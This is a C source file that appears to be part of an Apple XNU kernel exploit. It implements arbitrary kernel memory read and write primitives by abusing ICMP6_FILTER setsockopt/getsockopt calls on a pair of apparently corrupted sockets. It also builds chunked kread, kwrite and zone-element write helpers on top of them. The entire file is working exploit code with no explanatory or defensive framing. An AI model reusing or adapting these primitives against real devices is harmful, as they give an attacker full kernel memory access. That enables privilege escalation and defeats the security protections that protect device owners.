#include "krw.h"

#include <errno.h>
#include <mach/vm_param.h>
#include <netinet/icmp6.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>

volatile bool g_krw_fatal = false;

static void set_target_kaddr(uint64_t where) {
    if (g_krw_fatal) return;
    memset(g_ctx.control_data, 0, sizeof(g_ctx.control_data));
    memcpy(g_ctx.control_data, &where, sizeof(where));

    int res = setsockopt(g_ctx.control_socket, IPPROTO_ICMPV6, ICMP6_FILTER, g_ctx.control_data, sizeof(g_ctx.control_data));
    if (res != 0) {
        LOG_ERR("set_target_kaddr: setsockopt: %s (%d)", strerror(errno), errno);
        g_krw_fatal = true;
    }
}

static void early_kread(uint64_t where, void* read_buf, uint64_t size) {
    if (g_krw_fatal) { memset(read_buf, 0, size); return; }
    if (size > EARLY_KRW_LENGTH) {
        LOG_ERR("early_kread size > EARLY_KRW_LENGTH");
        g_krw_fatal = true;
        memset(read_buf, 0, size);
        return;
    }

    uint64_t page_mask = vm_page_size - 1;
    uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
    int64_t offset = 0;
    if ((where & ~page_mask) != (real_end & ~page_mask)) {
        offset = (int64_t)(EARLY_KRW_LENGTH - size);
    }

    set_target_kaddr(where - (uint64_t)offset);
    if (g_krw_fatal) { memset(read_buf, 0, size); return; }

    uint8_t tmp_buf[EARLY_KRW_LENGTH];
    socklen_t read_len = EARLY_KRW_LENGTH;
    int res = getsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, tmp_buf, &read_len);
    if (res != 0) {
        LOG_ERR("early_kread: getsockopt: %s (%d)", strerror(errno), errno);
        g_krw_fatal = true;
        memset(read_buf, 0, size);
        return;
    }

    memcpy(read_buf, tmp_buf + offset, size);
}

uint64_t early_kread64(uint64_t where) {
    uint64_t value = 0;
    early_kread(where, &value, sizeof(value));
    return value;
}

bool early_kread64_safe(uint64_t where, uint64_t *out) {
    if (g_krw_fatal) { *out = 0; return false; }

    uint64_t page_mask = vm_page_size - 1;
    uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
    int64_t offset = 0;
    if ((where & ~page_mask) != (real_end & ~page_mask)) {
        offset = (int64_t)(EARLY_KRW_LENGTH - sizeof(uint64_t));
    }

    uint64_t adjusted = where - (uint64_t)offset;
    memset(g_ctx.control_data, 0, sizeof(g_ctx.control_data));
    memcpy(g_ctx.control_data, &adjusted, sizeof(adjusted));
    int res = setsockopt(g_ctx.control_socket, IPPROTO_ICMPV6, ICMP6_FILTER, g_ctx.control_data, sizeof(g_ctx.control_data));
    if (res != 0) {
        *out = 0;
        return false;
    }

    uint8_t tmp_buf[EARLY_KRW_LENGTH];
    socklen_t read_len = EARLY_KRW_LENGTH;
    *out = 0;
    res = getsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, tmp_buf, &read_len);
    if (res != 0) {
        *out = 0;
        return false;
    }
    memcpy(out, tmp_buf + offset, sizeof(uint64_t));
    return true;
}

static void early_kwrite32bytes(uint64_t where, void* write_buf) {
    if (g_krw_fatal) return;
    set_target_kaddr(where);
    if (g_krw_fatal) return;

    int res = setsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, write_buf, EARLY_KRW_LENGTH);
    if (res != 0) {
        LOG_ERR("early_kwrite32bytes: setsockopt: %s (%d)", strerror(errno), errno);
        g_krw_fatal = true;
    }
}

void early_kwrite64(uint64_t where, uint64_t what) {
    if (g_krw_fatal) return;

    uint64_t page_mask = vm_page_size - 1;
    uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
    int64_t offset = 0;
    if ((where & ~page_mask) != (real_end & ~page_mask)) {
        offset = (int64_t)(EARLY_KRW_LENGTH - sizeof(what));
    }

    uint64_t adjusted = where - (uint64_t)offset;
    uint8_t tmp_buf[EARLY_KRW_LENGTH];
    early_kread(adjusted, tmp_buf, EARLY_KRW_LENGTH);
    if (g_krw_fatal) return;
    memcpy(tmp_buf + offset, &what, sizeof(what));

    set_target_kaddr(adjusted);
    if (g_krw_fatal) return;

    int res = setsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, tmp_buf, EARLY_KRW_LENGTH);
    if (res != 0) {
        LOG_ERR("early_kwrite64: setsockopt: %s (%d)", strerror(errno), errno);
        g_krw_fatal = true;
    }
}

void kread_length(uint64_t address, void* buffer, uint64_t size) {
    uint64_t remaining = size;
    uint64_t read_offset = 0;

    while (remaining != 0 && !g_krw_fatal) {
        uint64_t read_size = 0;
        if (remaining >= EARLY_KRW_LENGTH) {
            read_size = EARLY_KRW_LENGTH;
        } else {
            read_size = remaining % EARLY_KRW_LENGTH;
        }

        early_kread(address + read_offset, (uint8_t*)buffer + read_offset, read_size);
        remaining -= read_size;
        read_offset += read_size;
    }
}

void kwrite_length(uint64_t dst, void* src, uint64_t size) {
    uint64_t remaining = size;
    uint64_t write_offset = 0;

    while (remaining != 0 && !g_krw_fatal) {
        uint64_t write_size = 0;
        if (remaining >= EARLY_KRW_LENGTH) {
            write_size = EARLY_KRW_LENGTH;
        } else {
            write_size = remaining % EARLY_KRW_LENGTH;
        }

        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;

        if (write_size != EARLY_KRW_LENGTH) {
            kread_length(kwrite_dst_addr, g_ctx.kwrite_length_buffer, EARLY_KRW_LENGTH);
        }

        memcpy(g_ctx.kwrite_length_buffer, kwrite_src_addr, write_size);
        early_kwrite32bytes(kwrite_dst_addr, g_ctx.kwrite_length_buffer);

        remaining -= write_size;
        write_offset += write_size;
    }
}

bool kwrite_zone_element(uint64_t dst, void* src, uint64_t len) {
    if (len < CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
        LOG_ERR("kwrite_zone_element supports only size >= 0x20");
        return false;
    }

    uint64_t remaining = len;
    uint64_t write_offset = 0;

    while (remaining != 0 && !g_krw_fatal) {
        uint64_t write_size = remaining >= CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE ? CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE : (remaining % CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;

        if (write_size != CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
            uint64_t adjust = CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE - write_size;
            kwrite_dst_addr -= adjust;
            kwrite_src_addr -= adjust;
        }

        kwrite_length(kwrite_dst_addr, kwrite_src_addr, CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
        remaining -= write_size;
        write_offset += write_size;
    }

    return !g_krw_fatal;
}
